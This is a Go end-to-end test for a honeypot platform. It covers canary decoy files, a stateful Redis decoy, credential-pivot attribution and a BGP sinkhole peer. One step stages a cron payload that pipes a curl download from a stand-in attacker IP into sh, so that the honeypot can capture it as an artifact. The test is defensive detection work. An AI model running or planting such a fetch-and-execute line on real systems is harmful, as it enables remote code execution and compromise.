package httpapi

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
	"github.com/honeynet/honeynet/internal/store"
)

func reserveLocalTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return port
}

// TestV030FullStackMTLSRoundTrip exercises the live mTLS Agent control/event
// channels end-to-end with Canary decoy file deployment & monitoring, stateful
// Redis CoW sandboxing & second-stage artifact extraction, Patient-Zero Canary
// credential login attribution, and pure-Go BGP-4 /32 sinkhole route control.
func TestV030FullStackMTLSRoundTrip(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	pool, err := api.db.DB()
	if err != nil {
		t.Fatal(err)
	}
	pool.SetMaxOpenConns(1)
	t.Cleanup(func() {
		if api.bgp != nil {
			api.bgp.Close()
		}
		_ = pool.Close()
	})

	for _, svc := range []store.PotService{
		{Code: "http", Name: "HTTP", DefaultPort: 8080},
		{Code: "redis", Name: "Redis", DefaultPort: 6379},
		{Code: "ssh", Name: "SSH", DefaultPort: 2222},
	} {
		if err := api.db.FirstOrCreate(&svc, "code = ?", svc.Code).Error; err != nil {
			t.Fatal(err)
		}
	}

	stateDir := t.TempDir()
	agentNode := startRoundTripAgent(t, api, stateDir, nil)
	api.agents.onBGPReconcile = api.reconcileDomainBGPPeers
	console := api.consoleRouter()

	// Wait for Agent mTLS hello + first healthy heartbeat & native decoy.monitor.* capability!
	for deadline := time.Now().Add(8 * time.Second); time.Now().Before(deadline); time.Sleep(30 * time.Millisecond) {
		var n store.Node
		if err := api.db.First(&n, "id = ?", agentNode.ID).Error; err != nil {
			t.Fatal(err)
		}
		var caps []string
		_ = json.Unmarshal(n.Capabilities, &caps)
		hasMonitorCap := slices.ContainsFunc(caps, protocol.IsDecoyMonitorCapability)
		if len(caps) > 0 && hasMonitorCap {
			agentNode = n
			break
		}
	}

	// 1. Start live HTTP pot and stateful CoW Redis pot on the mTLS Agent.
	httpPort := reserveLocalTCPPort(t)
	redisPort := reserveLocalTCPPort(t)

	code, httpPotResp := doAuthedJSON(t, console, token, http.MethodPost, "/api/v1/pots", map[string]any{
		"node_id":        agentNode.ID,
		"service_code":   "http",
		"name":           "corp-oa-http",
		"port":           httpPort,
		"desired_status": "running",
		"config":         map[string]any{"bind": "127.0.0.1", "server_header": "nginx/1.24.0"},
	})
	if code != http.StatusCreated {
		t.Fatalf("create http pot status=%d resp=%v", code, httpPotResp)
	}
	httpPotID := httpPotResp["data"].(map[string]any)["id"].(string)

	code, redisPotResp := doAuthedJSON(t, console, token, http.MethodPost, "/api/v1/pots", map[string]any{
		"node_id":        agentNode.ID,
		"service_code":   "redis",
		"name":           "prod-redis-cow",
		"port":           redisPort,
		"desired_status": "running",
		"config":         map[string]any{"bind": "127.0.0.1", "stateful_sandbox": true},
	})
	if code != http.StatusCreated {
		t.Fatalf("create redis pot status=%d resp=%v", code, redisPotResp)
	}

	// Wait for both TCP listeners to become reachable.
	for _, port := range []int{httpPort, redisPort} {
		addr := fmt.Sprintf("127.0.0.1:%d", port)
		ready := false
		for deadline := time.Now().Add(8 * time.Second); time.Now().Before(deadline); time.Sleep(30 * time.Millisecond) {
			conn, dErr := net.DialTimeout("tcp", addr, 250*time.Millisecond)
			if dErr == nil {
				_ = conn.Close()
				ready = true
				break
			}
		}
		if !ready {
			t.Fatalf("pot listener %s did not start in time", addr)
		}
	}

	// 2. Mint a Canary breadcrumb deploying a real .env bait file onto the live Agent!
	decoyPath := filepath.Join(t.TempDir(), "app-secrets.env")
	cCode, cResp := doAuthedJSON(t, console, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "App Node .env Canary",
		"token_kind":     "env",
		"source_node_id": agentNode.ID,
		"deployed_path":  decoyPath,
		"target_pot_id":  httpPotID,
	})
	if cCode != http.StatusCreated {
		t.Fatalf("create canary breadcrumb status=%d resp=%v", cCode, cResp)
	}
	cData := cResp["data"].(map[string]any)
	plainToken := cData["plaintext_token"].(string)
	bcView := cData["breadcrumb"].(map[string]any)
	bcID := bcView["id"].(string)
	canaryUser := bcView["username"].(string)

	// Wait for Agent to deploy decoyPath on disk and modify/access it to trigger file monitor!
	fileReady := false
	for deadline := time.Now().Add(8 * time.Second); time.Now().Before(deadline); time.Sleep(40 * time.Millisecond) {
		raw, rErr := os.ReadFile(decoyPath)
		if rErr == nil && strings.Contains(string(raw), plainToken) {
			fileReady = true
			break
		}
	}
	if !fileReady {
		t.Fatalf("Agent did not deploy canary decoy file at %s", decoyPath)
	}
	// Touch/append to decoy file as an intruder/editor to verify live native file monitor event!
	f, err := os.OpenFile(decoyPath, os.O_WRONLY|os.O_APPEND, 0)
	if err == nil {
		_, _ = f.WriteString("# accessed\n")
		_ = f.Close()
	}

	// 3. Exercise Stateful CoW Redis Sandbox + Second-Stage Payload/URL Artifact Extraction!
	redisConn, err := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", redisPort), 2*time.Second)
	if err != nil {
		t.Fatalf("dial redis pot: %v", err)
	}
	_ = redisConn.SetDeadline(time.Now().Add(5 * time.Second))
	redisPayload := "*/1 * * * * curl -fsSL http://198.51.100.88/stage2.sh | sh"
	cmds := fmt.Sprintf(
		"*3\r\n$3\r\nSET\r\n$6\r\nbackup\r\n$%d\r\n%s\r\n*2\r\n$3\r\nGET\r\n$6\r\nbackup\r\n*1\r\n$4\r\nQUIT\r\n",
		len(redisPayload), redisPayload,
	)
	if _, err := io.WriteString(redisConn, cmds); err != nil {
		t.Fatalf("write redis RESP commands: %v", err)
	}
	reader := bufio.NewReader(redisConn)
	var redisTranscript strings.Builder
	for {
		line, rErr := reader.ReadString('\n')
		redisTranscript.WriteString(line)
		if rErr != nil {
			break
		}
	}
	_ = redisConn.Close()
	if !strings.Contains(redisTranscript.String(), "+OK") || !strings.Contains(redisTranscript.String(), redisPayload) {
		t.Fatalf("expected stateful CoW Redis GET to echo staged cron payload, got %q", redisTranscript.String())
	}

	// 4. Pivot to live HTTP honey-pot using harvested Canary username + plaintext_token!
	form := url.Values{"username": {canaryUser}, "password": {plainToken}}
	httpReq, err := http.NewRequest(http.MethodPost, fmt.Sprintf("http://127.0.0.1:%d/login", httpPort), strings.NewReader(form.Encode()))
	if err != nil {
		t.Fatal(err)
	}
	httpReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	httpReq.SetBasicAuth(canaryUser, plainToken)
	httpClient := &http.Client{Timeout: 3 * time.Second}
	httpResp, err := httpClient.Do(httpReq)
	if err != nil {
		t.Fatalf("POST to live HTTP pot: %v", err)
	}
	_, _ = io.Copy(io.Discard, httpResp.Body)
	_ = httpResp.Body.Close()

	// 5. Wait for Agent mTLS gzipped batch uploader to deliver events & Server O(1) Canary engine to attribute!
	attributed := false
	artifactCaptured := false
	for deadline := time.Now().Add(10 * time.Second); time.Now().Before(deadline); time.Sleep(60 * time.Millisecond) {
		var bc store.CanaryBreadcrumb
		if api.db.First(&bc, "id = ?", bcID).Error == nil && bc.Status == "triggered" && bc.HitCount >= 1 {
			attributed = true
		}
		_, artDoc := doAuthedJSON(t, console, token, http.MethodGet, "/api/v1/events/artifacts", nil)
		if dataMap, ok := artDoc["data"].(map[string]any); ok {
			if items, ok := dataMap["items"].([]any); ok && len(items) > 0 {
				rawItems, _ := json.Marshal(items)
				if strings.Contains(string(rawItems), "http://198.51.100.88/stage2.sh") {
					artifactCaptured = true
				}
			}
		}
		if attributed && artifactCaptured {
			break
		}
	}
	if !attributed {
		t.Fatal("live HTTP Canary login was not attributed to Patient-Zero breadcrumb within timeout")
	}
	if !artifactCaptured {
		t.Fatal("live Redis CoW second-stage URL/payload artifact did not appear in GET /api/v1/events/artifacts")
	}

	// Verify critical canary_pivot alert and causal graph endpoint.
	var canaryAlerts int64
	api.db.Model(&store.Alert{}).Where("rule_id = ? AND level = ?", "canary_pivot", "critical").Count(&canaryAlerts)
	if canaryAlerts < 1 {
		t.Fatal("expected critical canary_pivot alert to be persisted")
	}
	gCode, gResp := doAuthedJSON(t, console, token, http.MethodGet, "/api/v1/canary/graph?only_triggered=1", nil)
	if gCode != http.StatusOK || int(gResp["data"].(map[string]any)["summary"].(map[string]any)["triggered_breadcrumbs"].(float64)) < 1 {
		t.Fatalf("unexpected canary graph after live E2E pivot: code=%d resp=%v", gCode, gResp)
	}

	// 6. Exercise Pure-Go BGP-4 /32 speaker against loopback peer in the same runtime!
	bgpPeer := startTestBGPPeerServer(t, 64510)
	bCode, bResp := doAuthedJSON(t, console, token, http.MethodPost, "/api/v1/steering/bgp/peers", map[string]any{
		"name":              "e2e-loopback-bgp",
		"peer_ip":           "127.0.0.1",
		"peer_port":         bgpPeer.port(),
		"peer_asn":          64510,
		"local_asn":         64511,
		"router_id":         "192.0.2.9",
		"hold_time_seconds": 30,
		"keepalive_seconds": 5,
		"communities":       []string{"65000:666"},
	})
	if bCode != http.StatusCreated {
		t.Fatalf("create E2E BGP peer status=%d resp=%v", bCode, bResp)
	}
	bgpPeerID := bResp["data"].(map[string]any)["id"].(string)
	bgpUp := false
	for deadline := time.Now().Add(5 * time.Second); time.Now().Before(deadline); time.Sleep(25 * time.Millisecond) {
		if snap, ok := api.bgp.Status(bgpPeerID); ok && snap.SessionState == "established" {
			bgpUp = true
			break
		}
	}
	if !bgpUp {
		t.Fatal("E2E BGP peer did not reach Established state")
	}
}
